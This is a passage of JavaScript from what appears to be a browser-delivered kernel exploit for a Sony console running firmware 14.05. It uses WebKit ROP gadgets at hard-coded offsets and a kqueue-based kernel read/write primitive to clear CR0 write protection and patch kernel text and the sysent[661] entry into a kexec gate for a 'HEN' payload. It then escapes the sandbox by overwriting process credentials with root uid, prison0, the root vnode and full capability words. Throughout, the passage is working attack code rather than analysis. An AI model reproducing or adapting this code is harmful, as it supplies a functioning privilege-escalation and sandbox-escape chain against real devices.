      for (let fd = 0; fd < fdLimit; fd++) {
        if (fd === kqPipe.rfd || fd === kqPipe.wfd ||
            fd === so || fd === kqFd || fd === kqFakeFd)
          continue;
        const fp = rdq(kqFdOfiles.add32(fd * 8));
        if (!isKptr(fp)) continue;
        rdq(fp.add32(0x20));
        const type = leakBuf.dv.getUint16(0, true);
        if (type !== 5) continue;
        addOther(rdq(fp));
      }

      for (let i = 0; i < others.length; i++) {
        const next = (i + 1 < others.length) ? others[i + 1] : Q(0, 0);
        wrq(others[i].add32(0x28), next);
      }
      wrq(kqPair.yAddr.add32(0x28), others.length ? others[0] : Q(0, 0));
      wrq(fdp.add32(0x68), kqPair.yAddr);

      const headAfter = rdq(fdp.add32(0x68));
      if (!sameAddr(headAfter, kqPair.yAddr))
        throw new Error("headAfter mismatch " + hex(headAfter));
      kqRepairOk = 1;
      kqOtherCount = others.length;
      report("OOB KQ REPAIR ok=1 pipeFile=" + hex(pipeFile) +
        " pipe=" + hex(pipeObj) + " legit=" + hex(legit) +
        " headBefore=" + hex(headBefore) +
        " headBeforeOk=" + (sameAddr(headBefore, kqPair.yAddr) ? 1 : 0) +
        " headAfter=" + hex(headAfter) + " others=" + others.length);
    } catch (e) {
      kqRepairNote = String(e);
      report("OOB KQ REPAIR FAIL " + kqRepairNote);
    }
    /* Do not yield before the final restore/close. */
  }
  /* The KQ repair has restored the active kqueue/fd_kqlist.  Send the
     buffered KQ evidence now so a later gate/chain fault is still
     localized; the pre-repair trigger window stayed beacon-free. */
  flushKqReports();
  /* HEN has a long post-repair KQ phase (gate validation, jailbreak, gate
     arming, cleanup).  Keep reports buffered from here until the KQ is fully
     closed so sendBeacon allocations cannot perturb those KQ triggers. */
  if ((henRequested || rootRequested) && kqRequested && kqRepairOk && !dry)
    deferKqReports = true;

  /* Post-repair diagnostic controls.  Parse these only after repair so the
     pre-UMA/exact window executes exactly the same code as before. */
  const henStop = String(P.get("henstop") || "");
  const henTrace = P.get("hentrace") === "1";
  const henNoGrp = P.get("nogrp") === "1";
  const henMark = function (m) {
    if (!henTrace) return;
    try { rawReport("OOB " + (rootRequested ? "ROOT" : "HEN") + " TRACE " + m); }
    catch (_) {}
  };

  /* The route socket(s) are only needed for the KQ exact/OOB diagnostics.
     Close them after repair and before any HEN/gate text patch so the kernel
     patch phase does not run with a dangling local route socket.  The fake
     fd/kqueue/pipe remain live for the kernel-R/W patch chain and are closed
     by the final KQ cleanup after that phase. */
  let preHenRoute = -1, preHenRouteClosed = 0;
  if (kqRequested && kqRepairOk) {
    if (typeof so === "number" && so >= 0) {
      preHenRoute = so;
      try {
        const cr = sc(SYS_close, [so]);
        if (cr.i32 === 0) preHenRouteClosed = 1;
      } catch (_) {}
      so = -1;
    }
    if (umaState && umaState.routeFd >= 0) {
      const rf = umaState.routeFd;
      umaState.routeFd = -1;
      if (rf !== preHenRoute) {
        try {
          const cr2 = sc(SYS_close, [rf]);
          if (cr2.i32 === 0) preHenRouteClosed = 1;
        } catch (_) {}
      }
    }
    report("OOB PREHEN cleanup route=" + preHenRoute +
      " closed=" + preHenRouteClosed +
      " aioHeld=" + (umaState ? umaState.held : 0));
    henMark("prehen routeClosed=" + preHenRouteClosed +
      " aioHeld=" + (umaState ? umaState.held : 0));
  }

  let wpRan = false, wpClear = null, wpRestored = null, wpSkip = "";
  let henRan = false, henPatchOk = 0, henWpRestored = 0;
  let henSkip = "", henVerifyText = "";
  let henShellcodePending = false;
  let henStock661 = null, henHenBase = null;
  let henGatePlan = null;
  let gateRan = false, gateOk = 0;
  let gateSkip = "", gateVerifyText = "";
  let notifyOk = 0, notifyError = "", notifyResult = "";
  let jailOk = 0, jailNote = "";
  let rootOk = 0, rootUid = -1, rootEuid = -1, rootPid = -1, rootNote = "";
  let sandbox585 = -1, sandbox253 = -1;
  if (henRequested && kqRequested) {
    /* KQ+HEN: ufm42/wobkot post_jailbreak() gate flow.  Arm the temporary
       sysent[661] kexec entry, close/restore KQ, map the ring-0 HEN blob with
       jitshm+mmap, invoke it through the libkernel syscall-661 kexec stub, and
       let the blob restore sysent[661] after writing the 25 text sites plus
       the permanent sysent[11] HEN kexec gate. */
    if (!kbaseOk) {
      henSkip = "no-kbase";
    } else {
      try {
        const henBase = kbase.add32(HEN_BASE_BIAS);
        const cr0guess = ((cr0raw.low & 0xffffff00) | 0x33) >>> 0;
        if ((cr0raw.hi >>> 0) !== 0 ||
            (cr0guess & 1) === 0 || (cr0guess & 0x80000000) === 0) {
          henSkip = "cr0-sanity";
        } else {
          const cr0clear = (cr0guess & 0xfffeffff) >>> 0;
          const cr0set = (cr0guess | 0x10000) >>> 0;
          if (!WK) {
            const wkPat = [
              ["wk pop rdi", 0x2214d60, [0x5f, 0xc3]],
              ["wk pop rsi", 0xbe855, [0x5e, 0xc3]],
              ["wk pop rdx", 0x84b6ca, [0x5a, 0xc3]],
              ["wk pop rcx", 0x128bafe, [0x59, 0xc3]],
              ["wk pop r8", 0x19276a1, [0x47, 0x58, 0xc3]],
              ["wk pop r9", 0x19f15a1, [0x47, 0x59, 0xc3]],
              ["wk pop rax", 0x2ec83, [0x58, 0xc3]]
            ];
            for (let i = 0; i < wkPat.length; i++)
              checkBytes(wkPat[i][0], webBase.add32(wkPat[i][1]),
                wkPat[i][2]);
            WK = {
              popRdi: webBase.add32(0x2214d60),
              popRsi: webBase.add32(0xbe855),
              popRdx: webBase.add32(0x84b6ca),
              popRcx: webBase.add32(0x128bafe),
              popR8: webBase.add32(0x19276a1),
              popR9: webBase.add32(0x19f15a1),
              popRax: webBase.add32(0x2ec83)
            };
          }
          /* The blob validates the 0x1c0/0x1c8 invariants in ring 0.  With KQ
             validate the ff26 gadget and the live sysent[661] stock entry,
             which also confirms henBase; avoid an extra KQ read chain. */
          runStage(henReadBuf.at, henBase.add32(GATE_KEXEC_RVA), 2);
          if (henReadBuf.u8[0] !== 0xff || henReadBuf.u8[1] !== 0x26)
            throw new Error("kexec gadget bytes " +
              henReadBuf.u8[0].toString(16) + " " +
              henReadBuf.u8[1].toString(16));
          /* Verify the libkernel syscall-661 kexec stub now; invoking it is
             the only step after the temporary gate is armed. */
          for (let bi = 0; bi < HEN_KEXEC_STUB_PATTERN.length; bi++) {
            if ((p.read1(A(HEN_KEXEC_STUB_RVA + bi)) & 0xff) !==
                HEN_KEXEC_STUB_PATTERN[bi])
              throw new Error("kexec stub pattern mismatch at " + bi);
          }
          /* Read live stock sysent[661] fields so the blob can restore them
             after the ring-0 pass (wobkot restores them from kernel R/W). */
          runStage(henReadBuf.at, henBase.add32(HEN_SYSENT661_RVA), 0x30);
          const s661Narg = (henReadBuf.u8[0] | (henReadBuf.u8[1] << 8) |
            (henReadBuf.u8[2] << 16) | (henReadBuf.u8[3] << 24)) >>> 0;
          const s661Call = getQ(henReadBuf, 8);
          const s661Thr = (henReadBuf.u8[0x2c] | (henReadBuf.u8[0x2d] << 8) |
            (henReadBuf.u8[0x2e] << 16) | (henReadBuf.u8[0x2f] << 24)) >>> 0;
          const callLo = s661Call.low >>> 0;
          const imageLo = kbase.low >>> 0;
          const callInImage = (s661Call.hi >>> 0) === 0xffffffff &&
            callLo >= imageLo && callLo < ((imageLo + 0x4000000) >>> 0);
          if (!(s661Narg <= 8 && s661Thr <= 8 && callInImage))
            throw new Error("sysent661 stock sanity narg=" + s661Narg +
              " thrcnt=" + s661Thr + " sycall=" + hex(s661Call));
          const gateSites = [];
          let gateOff = 0;
          const addGate = function (rva, bytes) {
            if (gateOff + bytes.length > henPatchData.u8.length)
              throw new Error("gate data overflow at rva 0x" +
                rva.toString(16));
            henPatchData.u8.set(bytes, gateOff);
            gateSites.push({ rva: rva, off: gateOff, len: bytes.length });
            gateOff += bytes.length;
          };
          addGate(HEN_SYSENT661_RVA, hexBytes("02000000"));
          addGate(HEN_SYSENT661_RVA + 0x2c, hexBytes("01000000"));
          addGate(HEN_SYSENT661_RVA + 8,
            u64Bytes(henBase.add32(GATE_KEXEC_RVA)));
          if (gateSites.length !== 3)
            throw new Error("gate site count " + gateSites.length);
          henStock661 = { narg: s661Narg, thrcnt: s661Thr, call: s661Call };
          henHenBase = henBase;
          henGatePlan = {
            henBase: henBase,
            cr0clear: cr0clear,
            cr0set: cr0set,
            stock: henStock661,
            sites: gateSites,
            nextOff: gateOff
          };
          report("OOB HEN GATE plan mode=sysent661 sites=3 stock=" +
            s661Narg + "/" + s661Thr + "/" + hex(s661Call) +
            " (arming waits for jailbreak)");
          henMark("gate-plan stock=" + s661Narg + "/" + s661Thr + "/" +
            hex(s661Call));
        }
      } catch (e) {
        henSkip = "hen-gate:" + String(e && e.message ? e.message : e);
        report("OOB HEN GATE FAIL " + henSkip);
      }
    }
  } else if (henRequested) {
    if (!kbaseOk) {
      henSkip = "no-kbase";
    } else {
      if (!henTable) {
        try {
          if (typeof env.loadHenTable !== "function")
            throw new Error("no table loader");
          await env.loadHenTable();
          if (typeof window === "undefined" || !window.__HEN1405)
            throw new Error("table missing after load");
          acceptHenTable(window.__HEN1405);
        } catch (e) {
          henSkip = "table-load:" + String(e && e.message ? e.message : e);
        }
      }
      if (!henSkip) {
      const cr0guess = ((cr0raw.low & 0xffffff00) | 0x33) >>> 0;
      if ((cr0raw.hi >>> 0) !== 0 ||
          (cr0guess & 1) === 0 || (cr0guess & 0x80000000) === 0) {
        henSkip = "cr0-sanity";
      } else {
        const cr0clear = (cr0guess & 0xfffeffff) >>> 0;
        const cr0set = (cr0guess | 0x10000) >>> 0;
        try {
          const henBase = kbase.add32(HEN_BASE_BIAS);
          if (!WK) {
            const wkPat = [
              ["wk pop rdi", 0x2214d60, [0x5f, 0xc3]],
              ["wk pop rsi", 0xbe855, [0x5e, 0xc3]],
              ["wk pop rdx", 0x84b6ca, [0x5a, 0xc3]],
              ["wk pop rcx", 0x128bafe, [0x59, 0xc3]],
              ["wk pop r8", 0x19276a1, [0x47, 0x58, 0xc3]],
              ["wk pop r9", 0x19f15a1, [0x47, 0x59, 0xc3]],
              ["wk pop rax", 0x2ec83, [0x58, 0xc3]]
            ];
            for (let i = 0; i < wkPat.length; i++)
              checkBytes(wkPat[i][0], webBase.add32(wkPat[i][1]),
                wkPat[i][2]);
            WK = {
              popRdi: webBase.add32(0x2214d60),
              popRsi: webBase.add32(0xbe855),
              popRdx: webBase.add32(0x84b6ca),
              popRcx: webBase.add32(0x128bafe),
              popR8: webBase.add32(0x19276a1),
              popR9: webBase.add32(0x19f15a1),
              popRax: webBase.add32(0x2ec83)
            };
          }
          let invPre = true;
          report("OOB HEN PRECHECK start");
          for (let i = 0; i < henTable.INVARIANTS.length; i++) {
            const inv = henTable.INVARIANTS[i];
            const want = hexBytes(inv[1]);
            runStage(henReadBuf.at, henBase.add32(inv[0]), want.length);
            for (let k = 0; k < want.length; k++) {
              if (henReadBuf.u8[k] !== want[k]) {
                invPre = false;
                break;
              }
            }
            if (!invPre) break;
          }
          if (!invPre) {
            henSkip = "invariant-failed";
          } else {
            const sites = buildHenPatches(henBase);
            if (sites.length !== 28)
              throw new Error("site count " + sites.length);
            wpCritSetBuf.dv.setUint32(0, 2, true);
            wpCritOrigBuf.dv.setUint32(0, crit >>> 0, true);
            wpAfterBuf.u8.fill(0);
  report("OOB HEN APPLY mode=per-site sites=" + sites.length +
    " cli=1 sti=0");
            /* One site per short kernel ROP chain.  The hunt8 path proved
               that applying the 28 HEN sites through separate syscall
               contexts is safe; a single 28-site chain can run across
               interrupts and trigger the kernel stack protector. */
            for (let si = 0; si < sites.length; si++)
            runHenPatchChain(henBase, Q(cr0clear, 0),
                Q(cr0set, 0), [sites[si]]);
            henRan = true;
            runReadControl(kbase.add32(0x90fd60), wpAfterBuf.at);
            const wpAfter = getQ(wpAfterBuf, 0);
            henWpRestored = ((wpAfter.low & 0x10000) !== 0) ? 1 : 0;
            if (!henWpRestored) {
              henSkip = "wp-not-restored";
            } else {
              const rdRva = function (rva, n) {
                runStage(henReadBuf.at, henBase.add32(rva), n);
                return Array.prototype.slice.call(henReadBuf.u8, 0, n);
              };
              const vs = henTable.verifyStatic(rdRva);
              const vr = henTable.verifyRuntimeSysent(rdRva);
              runStage(henReadBuf.at, henBase.add32(0x1102d88), 8);
              const sycall = getQ(henReadBuf, 0);
              const kexec = henBase.add32(henTable.KEXEC_GADGET >>> 0);
              const dynOk = sameAddr(sycall, kexec);
              const invOk = !!(vs && vs.invariants);
              const txtOk = !!(vs && vs.patched);
              const sysOk = !!(vr && vr.patched);
              henPatchOk = (invOk && txtOk && sysOk && dynOk) ? 1 : 0;
              henVerifyText = "inv=" + (invOk ? 1 : 0) +
                " text=" + (txtOk ? 1 : 0) +
                " sysent=" + (sysOk ? 1 : 0) +
                " dyn=" + (dynOk ? 1 : 0);
              if (!henPatchOk && !henSkip)
                henSkip = "verify-failed";
            }
          }
        } catch (e) {
          henSkip = "exception:" + String(e && e.message ? e.message : e);
        }
      }
      }
    }
  } else if (elfldrRequested) {
    if (!kbaseOk) {
      gateSkip = "no-kbase";
    } else {
      try {
        const henBase = kbase.add32(HEN_BASE_BIAS);
        let invOk = true;
        for (let i = 0; i < GATE_INVARIANTS.length; i++) {
          const inv = GATE_INVARIANTS[i];
          const want = hexBytes(inv[1]);
          runStage(henReadBuf.at, henBase.add32(inv[0]), want.length);
          for (let k = 0; k < want.length; k++) {
            if (henReadBuf.u8[k] !== want[k]) {
              invOk = false;
              break;
            }
          }
          if (!invOk) break;
        }
        const rdRva = function (rva, n) {
          runStage(henReadBuf.at, henBase.add32(rva), n);
          return Array.prototype.slice.call(henReadBuf.u8, 0, n);
        };
        const preNarg = rdRva(0x1102d80, 4);
        const preThr = rdRva(0x1102dac, 4);
        const stockOk =
          preNarg[0] === 0 && preNarg[1] === 0 &&
          preNarg[2] === 0 && preNarg[3] === 0 &&
          preThr[0] === 4 && preThr[1] === 0 &&
          preThr[2] === 0 && preThr[3] === 0;
        if (!invOk) {
          gateSkip = "invariant-failed";
        } else if (!stockOk) {
          report("OOB KEXEC GATE stock-fail narg=" + preNarg.join(",") +
            " thrcnt=" + preThr.join(","));
          gateSkip = "sysent-not-stock";
        } else {
          const gateSites = buildKexecGatePatches(henBase);
          if (gateSites.length !== 3)
            throw new Error("gate site count " + gateSites.length);
          const cr0guess = ((cr0raw.low & 0xffffff00) | 0x33) >>> 0;
          if ((cr0raw.hi >>> 0) !== 0 ||
              (cr0guess & 1) === 0 || (cr0guess & 0x80000000) === 0) {
            gateSkip = "cr0-sanity";
          } else {
            const cr0clear = (cr0guess & 0xfffeffff) >>> 0;
            const cr0set = (cr0guess | 0x10000) >>> 0;
            if (!WK) {
              const wkPat = [
                ["wk pop rdi", 0x2214d60, [0x5f, 0xc3]],
                ["wk pop rsi", 0xbe855, [0x5e, 0xc3]],
                ["wk pop rdx", 0x84b6ca, [0x5a, 0xc3]],
                ["wk pop rcx", 0x128bafe, [0x59, 0xc3]],
                ["wk pop r8", 0x19276a1, [0x47, 0x58, 0xc3]],
                ["wk pop r9", 0x19f15a1, [0x47, 0x59, 0xc3]],
                ["wk pop rax", 0x2ec83, [0x58, 0xc3]]
              ];
              for (let i = 0; i < wkPat.length; i++)
                checkBytes(wkPat[i][0], webBase.add32(wkPat[i][1]),
                  wkPat[i][2]);
              WK = {
                popRdi: webBase.add32(0x2214d60),
                popRsi: webBase.add32(0xbe855),
                popRdx: webBase.add32(0x84b6ca),
                popRcx: webBase.add32(0x128bafe),
                popR8: webBase.add32(0x19276a1),
                popR9: webBase.add32(0x19f15a1),
                popRax: webBase.add32(0x2ec83)
              };
            }
            wpCritSetBuf.dv.setUint32(0, 2, true);
            wpCritOrigBuf.dv.setUint32(0, crit >>> 0, true);
            wpAfterBuf.u8.fill(0);
            report("OOB KEXEC GATE mode=sysent-only per-site=1 sites=" +
              gateSites.length + " cr0wp=1");
            for (let i = 0; i < gateSites.length; i++)
              runHenPatchChain(henBase, Q(cr0clear, 0),
                Q(cr0set, 0), [gateSites[i]]);
            gateRan = true;
            runReadControl(kbase.add32(0x90fd60), wpAfterBuf.at);
            const wpAfter = getQ(wpAfterBuf, 0);
            if ((wpAfter.low & 0x10000) === 0) {
              gateSkip = "wp-not-restored";
            } else {
              const postNarg = rdRva(0x1102d80, 4);
              const postThr = rdRva(0x1102dac, 4);
              runStage(henReadBuf.at, henBase.add32(0x1102d88), 8);
              const sycall = getQ(henReadBuf, 0);
              const kexec = henBase.add32(GATE_KEXEC_RVA);
              const dynOk = sameAddr(sycall, kexec);
              const sysOk =
                postNarg[0] === 2 && postNarg[1] === 0 &&
                postNarg[2] === 0 && postNarg[3] === 0 &&
                postThr[0] === 1 && postThr[1] === 0 &&
                postThr[2] === 0 && postThr[3] === 0;
              gateOk = (sysOk && dynOk) ? 1 : 0;
              gateVerifyText = "sysent=" + (sysOk ? 1 : 0) +
                " dyn=" + (dynOk ? 1 : 0);
              report("OOB KEXEC GATE verify syscall=" + hex(sycall) +
                " want=" + hex(kexec) + " " + gateVerifyText);
              if (!gateOk && !gateSkip)
                gateSkip = "verify-failed";
            }
          }
        }
      } catch (e) {
        gateSkip = "exception:" + String(e && e.message ? e.message : e);
      }
    }
  } else if (wpRequested) {
    if (!kbaseOk) {
      wpSkip = "no-kbase";
    } else {
      const cr0guess = ((cr0raw.low & 0xffffff00) | 0x33) >>> 0;
      if ((cr0raw.hi >>> 0) !== 0 ||
          (cr0guess & 1) === 0 || (cr0guess & 0x80000000) === 0) {
        wpSkip = "cr0-sanity";
      } else {
        const cr0clear = (cr0guess & 0xfffeffff) >>> 0;
        const cr0set = (cr0guess | 0x10000) >>> 0;
        wpCritSetBuf.dv.setUint32(0, 2, true);
        wpCritOrigBuf.dv.setUint32(0, crit >>> 0, true);
        wpVerifyBuf.u8.fill(0);
        wpAfterBuf.u8.fill(0);
        runWpTestChain(cr4, Q(cr0clear, 0), Q(cr0set, 0));
        const wpVerify = getQ(wpVerifyBuf, 0);
        wpClear = ((wpVerify.low & 0x10000) === 0) ? 1 : 0;
        wpRan = true;
        runReadControl(kbase.add32(0x90fd60), wpAfterBuf.at);
        const wpAfter = getQ(wpAfterBuf, 0);
        wpRestored = ((wpAfter.low & 0x10000) !== 0) ? 1 : 0;
      }
    }
  }

  /* HEN's sys_jailbreak() is the sandbox escape: root uid/gid, cr_prison
     from the PRISON0 pointer holder, root vnode, Sony max device-access
     auth id, and full Sony capability words.  Apply it with the still-live
     KQ kernel R/W before the final KQ close. */
  if ((notifyRequested || henRequested || rootRequested) && kqRequested &&
      kqRepairOk && kbaseOk && kqFakeInstalled &&
      !(henRequested && (henSkip || !henGatePlan ||
        henStop === "plan"))) {
    henMark("jailbreak-start");
    try {
      const jb = alloc(0x100);
      const jrdq = function (addr) {
        runStage(jb.at, addr, 8);
        return getQ(jb, 0);
      };
      const jwr = function (addr, len) {
        runStage(addr, jb.at, len);
      };
      const isPtr = function (v) {
        return v && ((v.low >>> 0) !== 0) &&
          ((v.hi >>> 0) >= 0xffff8000);
      };
      const ucred = jrdq(proc.add32(0x40));
      let tdUcred = jrdq(td.add32(0x130));
      const kbaseH = kbase.add32(HEN_BASE_BIAS);
      const prisonPtr = jrdq(kbaseH.add32(0x111fa18));
      if (!isPtr(ucred) || !isPtr(prisonPtr)) {
        throw new Error("bad ptrs ucred=" + hex(ucred) +
          " prison=" + hex(prisonPtr));
      }
      /* Root vnode from prison0->pr_root (FreeBSD 9 struct prison +0xb0).
         +0xb8 is pr_ip4s/pr_ip6s (both 0 for prison0), NOT pr_root; reading
         +0xb8 was the mxxt07k4 pr_root=0 failure.  The Scene ROOTVNODE global
         0x2136e90 sits outside the static 14.05 LOAD and may fault; read the
         bounded prison block instead.  pr_childmax (+0xf4=999999), pr_allow
         (+0xf8=0x7f) and the pr_name/pr_path tail confirm the layout. */
      runStage(jb.at, prisonPtr, 0x100);
      const prChildmax = jb.dv.getUint32(0xf4, true);
      const prAllow = jb.dv.getUint32(0xf8, true);
      const prIp4s = jb.dv.getUint32(0xb8, true);
      const prIp6s = jb.dv.getUint32(0xbc, true);
      const rootvnodePtr = getQ(jb, 0xb0);
      if (prChildmax !== 999999 || !isPtr(rootvnodePtr)) {
        throw new Error("prison layout bad childmax=" + prChildmax +
          " allow=0x" + prAllow.toString(16) +
          " pr_root=" + hex(rootvnodePtr) +
          " ip4s=" + prIp4s + " ip6s=" + prIp6s +
          " prison=" + hex(prisonPtr));
      }
      henMark("jailbreak-prison prison=" + hex(prisonPtr) +
        " rootvnode=" + hex(rootvnodePtr) + " ip4s=" + prIp4s +
        " ip6s=" + prIp6s);
      if (!isPtr(tdUcred)) tdUcred = ucred;
      const creds = [ucred];
      if (!sameAddr(tdUcred, ucred)) creds.push(tdUcred);

      for (let ci = 0; ci < creds.length; ci++) {
        const c = creds[ci];
        /* Batch c+0x04..0x6f: preserve unrelated bytes, patch uid/ruid,
           svuid/ngroups/rgid/svgid, cr_prison, and Sony auth/cap words. */
        runStage(jb.at, c.add32(0x04), 0x6c);
        jb.u8.fill(0, 0, 8);
        jb.u8.fill(0, 8, 24);
        jb.dv.setUint32(12, 1, true);
        putQ(jb.dv, 0x2c, prisonPtr);
        putQ(jb.dv, 0x54, Q(0x13, 0x38010000));
        putQ(jb.dv, 0x5c, Q(0xffffffff, 0xffffffff));
        putQ(jb.dv, 0x64, Q(0xffffffff, 0xffffffff));
        jwr(c.add32(0x04), 0x6c);
        henMark("jailbreak-cred ci=" + ci + " c=" + hex(c) +
          " ucred=" + hex(ucred));
        /* cr_groups[0] */
        const groupsPtr = jrdq(c.add32(0x118));
        henMark("jailbreak-groups ptr=" +
          (isPtr(groupsPtr) ? hex(groupsPtr) : "skip") +
          " nogrp=" + (henNoGrp ? 1 : 0));
        if (!henNoGrp && isPtr(groupsPtr)) {
          jb.dv.setUint32(0, 0, true);
          jwr(groupsPtr, 4);
        }
      }
      /* filedesc fd_rdir / fd_jdir */
      putQ(jb.dv, 0, rootvnodePtr);
      putQ(jb.dv, 8, rootvnodePtr);
      jwr(fdp.add32(0x18), 0x10);
      henMark("jailbreak-fddir fdp=" + hex(fdp) +
        " root=" + hex(rootvnodePtr));

      runStage(jb.at, ucred.add32(0x04), 0x6c);
      const urAfter = getQ(jb, 0);
      const prisonAfter = getQ(jb, 0x2c);
      const typeAfter = getQ(jb, 0x54);
      const credAfter = getQ(jb, 0x5c);
      const capAfter = getQ(jb, 0x64);
      runStage(jb.at, fdp.add32(0x18), 0x10);
      const rdirAfter = getQ(jb, 0);
      const jdirAfter = getQ(jb, 8);
      const allOnes = Q(0xffffffff, 0xffffffff);
      const ok =
        urAfter.low === 0 && urAfter.hi === 0 &&
        sameAddr(prisonAfter, prisonPtr) &&
        sameAddr(typeAfter, Q(0x13, 0x38010000)) &&
        sameAddr(credAfter, allOnes) &&
        sameAddr(capAfter, allOnes) &&
        sameAddr(rdirAfter, rootvnodePtr) &&
        sameAddr(jdirAfter, rootvnodePtr);
      henMark("jailbreak-verify ok=" + (ok ? 1 : 0) +
        " rdir=" + hex(rdirAfter) + " jdir=" + hex(jdirAfter));
      if (!ok) {
        throw new Error("verify uid=" + hex(urAfter) +
          " prison=" + hex(prisonAfter) + " auth=" + hex(typeAfter) +
          " caps=" + hex(credAfter) + "/" + hex(capAfter) +
          " rootdirs=" + hex(rdirAfter) + "/" + hex(jdirAfter));
      }
      jailOk = 1;
      report("OOB JAILBREAK ok=1 ucred=" + hex(ucred) +
        " tdUcred=" + (sameAddr(tdUcred, ucred) ? "same" : hex(tdUcred)) +
        " prison=" + hex(prisonPtr) + " rootvnode=" + hex(rootvnodePtr) +
        " uid=0 auth=" + hex(typeAfter) + " caps=all");
  } catch (e) {
      jailNote = String(e && e.message ? e.message : e);
      henMark("jailbreak-fail " + jailNote);
      report("OOB JAILBREAK FAIL " + jailNote);
    }
  }

  /* Optional clean stop after jailbreak (do not arm the temporary gate). */
  if (henRequested && kqRequested && henStop === "jail") {
    if (jailOk) {
      henSkip = "henstop-jail";
      report("OOB HEN STOP henstop=jail jail=1");
      henMark("henstop-jail jail=1");
    } else {
      if (!henSkip) henSkip = "jailbreak-failed";
      report("OOB HEN STOP henstop=jail jail=0");
      henMark("henstop-jail jail=0");
    }
  }

  /* Arm the wobkot temporary sysent[661] kexec gate only after the jailbreak
     succeeded, immediately before KQ teardown.  This keeps the armed window
     as short as possible; if jailbreak fails, nothing is armed. */
  if (henRequested && kqRequested && henGatePlan && !henSkip) {
    if (!jailOk) {
      henSkip = "jailbreak-failed";
      report("OOB HEN GATE skip jailbreak-failed (gate not armed)");
    } else if (!kqRequested || !kqRepairOk || !kbaseOk || !kqFakeInstalled) {
      henSkip = "pre-arm-kq-not-ready";
      report("OOB HEN GATE skip pre-arm-kq-not-ready (gate not armed)");
    } else {
      const plan = henGatePlan;
      let gateArmed = false;
      let gateOff = plan.nextOff;
      try {
        report("OOB HEN GATE mode=sysent661 sites=3 stock=" +
          plan.stock.narg + "/" + plan.stock.thrcnt + "/" +
          hex(plan.stock.call));
        /* One CR0.WP-clear chain writes narg, thrcnt, then sy_call last. */
        gateArmed = true;
        henMark("gate-arm-start");
        runHenPatchChain(plan.henBase, Q(plan.cr0clear, 0),
          Q(plan.cr0set, 0), plan.sites);
        henMark("gate-arm-wrote");
        runStage(henReadBuf.at,
          plan.henBase.add32(HEN_SYSENT661_RVA), 0x30);
        const gNarg = Array.prototype.slice.call(henReadBuf.u8, 0, 4);
        const gThr = Array.prototype.slice.call(henReadBuf.u8, 0x2c, 0x30);
        const gCall = getQ(henReadBuf, 8);
        const gWant = plan.henBase.add32(GATE_KEXEC_RVA);
        const gOk =
          gNarg[0] === 2 && gNarg[1] === 0 &&
          gNarg[2] === 0 && gNarg[3] === 0 &&
          gThr[0] === 1 && gThr[1] === 0 &&
          gThr[2] === 0 && gThr[3] === 0 &&
          sameAddr(gCall, gWant);
        if (!gOk)
          throw new Error("gate-verify narg=" + gNarg.join(",") +
            " thrcnt=" + gThr.join(",") + " sycall=" + hex(gCall));
        wpAfterBuf.u8.fill(0);
        runReadControl(kbase.add32(0x90fd60), wpAfterBuf.at);
        const wpAfter = getQ(wpAfterBuf, 0);
        henWpRestored = ((wpAfter.low & 0x10000) !== 0) ? 1 : 0;
        if (!henWpRestored) throw new Error("wp-not-restored");
        henShellcodePending = true;
        henMark("gate-arm-ok wpRestored=" + henWpRestored);
        report("OOB HEN GATE ok=1 gate=sysent661 sy_narg=2 sy_thrcnt=1" +
          " sy_call=" + hex(gCall) + " wpRestored=1");
      } catch (ge) {
        if (gateArmed && plan.stock) {
          try {
            const rn = plan.stock.narg;
            const rt = plan.stock.thrcnt;
            const rb = [
              [HEN_SYSENT661_RVA + 8, u64Bytes(plan.stock.call)],
              [HEN_SYSENT661_RVA, [rn & 0xff, (rn >>> 8) & 0xff,
                (rn >>> 16) & 0xff, (rn >>> 24) & 0xff]],
              [HEN_SYSENT661_RVA + 0x2c, [rt & 0xff, (rt >>> 8) & 0xff,
                (rt >>> 16) & 0xff, (rt >>> 24) & 0xff]]
            ];
            const rsites = [];
            for (let rbi = 0; rbi < rb.length; rbi++) {
              const b = rb[rbi][1];
              if (gateOff + b.length > henPatchData.u8.length) break;
              henPatchData.u8.set(b, gateOff);
              rsites.push({ rva: rb[rbi][0], off: gateOff, len: b.length });
              gateOff += b.length;
            }
            if (rsites.length === rb.length)
              runHenPatchChain(plan.henBase, Q(plan.cr0clear, 0),
                Q(plan.cr0set, 0), rsites);
            else
              throw new Error("restore data overflow");
            report("OOB HEN GATE restore=1 after-failure");
          } catch (re) {
            report("OOB HEN GATE restore-failed " +
              String(re && re.message ? re.message : re));
          }
        }
        henSkip = "hen-gate:" + String(ge && ge.message ? ge.message : ge);
        henMark("gate-arm-fail " + henSkip);
        report("OOB HEN GATE FAIL " + henSkip);
      }
    }
  } else if (henRequested && kqRequested && !henSkip && !jailOk) {
    henSkip = "jailbreak-failed";
    report("OOB HEN GATE skip jailbreak-failed (gate not armed)");
  }

  let wpText = "";
  if (kqRequested) {
    henMark("kq-close-start");
    if (kqFakeInstalled && kqFdOfiles && kqFakeFd >= 0) {
      runStage(kqFdOfiles.add32(kqFakeFd * 8), kqZero.at, 8);
    }
    if (kqRepairOk && kqFakeInstalled && kqPipe && kqFd >= 0) {
      try {
        const crKq = sc(SYS_close, [kqFd]);
        const crR = sc(SYS_close, [kqPipe.rfd]);
        const crW = sc(SYS_close, [kqPipe.wfd]);
        kqClosed = (crKq.i32 === 0 && crR.i32 === 0 && crW.i32 === 0) ? 1 : 0;
        report("OOB KQ CLOSE kqFd=" + kqFd + " pipe=" + kqPipe.rfd + "," +
          kqPipe.wfd + " ok=" + kqClosed);
      } catch (e) {
        report("OOB KQ CLOSE FAIL " + String(e));
      }
    }
    umaRestorePin(umaState);
    report("OOB KQ RESTORED fd_ofiles[" + kqFakeFd + "]=" +
      (kqFakeInstalled ? "0" : "unavailable") +
      " fdp=" + hex(fdp) + " td=" + hex(td) + " kbase=" + hex(kbase) +
      " repair=" + kqRepairOk +
      (kqOtherCount ? " others=" + kqOtherCount : "") +
      " closed=" + kqClosed +
      (kqRepairNote ? " repairFail=" + kqRepairNote : ""));
  } else {
    /* Restore the fields overwritten by the 0x38-byte OOB.  In the 14.05
       struct filedesc the pointer at +0x30 is fd_map (the embedded map at
       fdp+0x150), not scalar lastfile/freefile fields; those start at +0x38
       and were not overwritten.  cdir/rdir/jdir are left null. */
    template.u8.fill(0);
    putQ(template.dv, 0x00, fdp.add32(0x98));
    putQ(template.dv, 0x08, fdp.add32(0x138));
    template.dv.setUint32(0x28, 0x14, true);
    putQ(template.dv, 0x30, fdp.add32(0x150));
    runStage(fdp, template.at, 0x38);

    if (wpRequested && !henRequested) {
      wpText = wpRan
